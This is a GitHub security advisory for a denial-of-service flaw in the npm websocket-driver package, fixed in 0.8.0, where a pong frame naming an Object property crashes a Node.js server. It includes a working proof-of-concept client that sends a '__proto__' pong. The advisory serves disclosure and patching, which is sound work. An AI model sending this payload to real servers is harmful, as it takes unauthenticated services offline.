---
id: "ghsa-9g4r-f5gq-qjrr"
title: "GHSA-9g4r-f5gq-qjrr: websocket-driver: Denial of service triggered by client sending a single pong frame"
aliases:
  - "GHSA-9g4r-f5gq-qjrr"
  - "CVE-2026-140005"
order: 79738798
ghsa:
  id: "GHSA-9g4r-f5gq-qjrr"
  severity: "HIGH"
  published: "2026-12-01T18:19:11Z"
  modified: "2026-12-01T18:19:11Z"
  ecosystems:
    - "npm"
  packages:
    - "websocket-driver"
  cwes:
    - "CWE-248"
    - "CWE-754"
---

# GHSA-9g4r-f5gq-qjrr: websocket-driver: Denial of service triggered by client sending a single pong frame

| Field | Value |
| --- | --- |
| Advisory | GHSA-9g4r-f5gq-qjrr |
| Aliases | CVE-2026-140005 |
| GitHub severity | HIGH |
| CVSS_V3 | `CVSS:3.1/AV:N/AC:L/PR:N/UI:N/S:U/C:N/I:N/A:H` |
| Weaknesses | [CWE-248](https://cwe.mitre.org/data/definitions/248.html), [CWE-754](https://cwe.mitre.org/data/definitions/754.html) |
| Published | 2026-12-01T18:19:11Z |
| Modified | 2026-12-01T18:19:11Z |
| Reviewed by GitHub | 2026-12-01T18:19:11Z |
| Published by NVD | 2026-11-30T22:17:30Z |
| GitHub reviewed | true |
| OSV schema | 1.4.0 |

## Affected packages

Ranges list OSV events: a version is affected from each "introduced" version up to (not including) the next "fixed" version, or through "last_affected".

| Ecosystem | Package | Affected ranges | Last known affected |
| --- | --- | --- | --- |
| npm | websocket-driver | introduced 0, fixed 0.8.0 |  |

## Details

##### Summary

An unauthenticated remote client can trigger an instant crash and denial of service by sending a WebSocket pong frame with specific content.

##### Details

This library lets a WebSocket connection send a ping frame to the remote peer and register a callback for when the corresponding pong frame is received. These callbacks are stored in a JavaScript object and indexed on the ping message content. This means the remote peer can invoke Object properties by sending a pong frame whose payload is the name of an Object method, for example `hasOwnProperty`. If the message names a field whose value is not a function, and the local peer never sent a ping with that content, then the local peer will attempt to call a non-function value, producing an error that crashes the process on Node.js v22 and below.

##### Proof of concept

Given a server running `websocket-driver`:

```js
const net = require('net')
const ws = require('websocket-driver')

let server = net.createServer((conn) => {
  let driver = ws.server()

  driver.on('connect', () => {
    if (ws.isWebSocket(driver)) driver.start()
  })

  driver.on('close', () => conn.end())
  conn.pipe(driver.io).pipe(conn)
})

server.listen(8000)
```

A client can connect and send a single pong frame with content `__proto__`. This will cause the server to crash.

```js
const net = require('net')
const ws = require('websocket-driver')

let driver = ws.client('ws://127.0.0.1:8000/')
let tcp = net.connect(8000, '127.0.0.1')
tcp.pipe(driver.io).pipe(tcp)

tcp.on('connect', () => {
  driver.start()
  driver.pong('__proto__')
})
```

The client can also cause the server to invoke any other Object method, for example `hasOwnProperty`, as an unbound function with no arguments. To the best of our knowledge, none of the built-in Object methods have any destructive effects other than to throw an exception if called incorrectly.

##### Impact

Users running a server using `websocket-driver` to handle WebSocket connections are vulnerable to denial of service triggered by a single frame sent by an unauthenticated client. The only known mitigation is to upgrade to a patched release.

## References

- WEB: <https://github.com/faye/websocket-driver-node/security/advisories/GHSA-9g4r-f5gq-qjrr>
- ADVISORY: <https://nvd.nist.gov/vuln/detail/CVE-2026-140005>
- WEB: <https://github.com/faye/websocket-driver-node/commit/b47e6e50dd13535d4d44debe367361e3af39eb82>
- PACKAGE: <https://github.com/faye/websocket-driver-node>
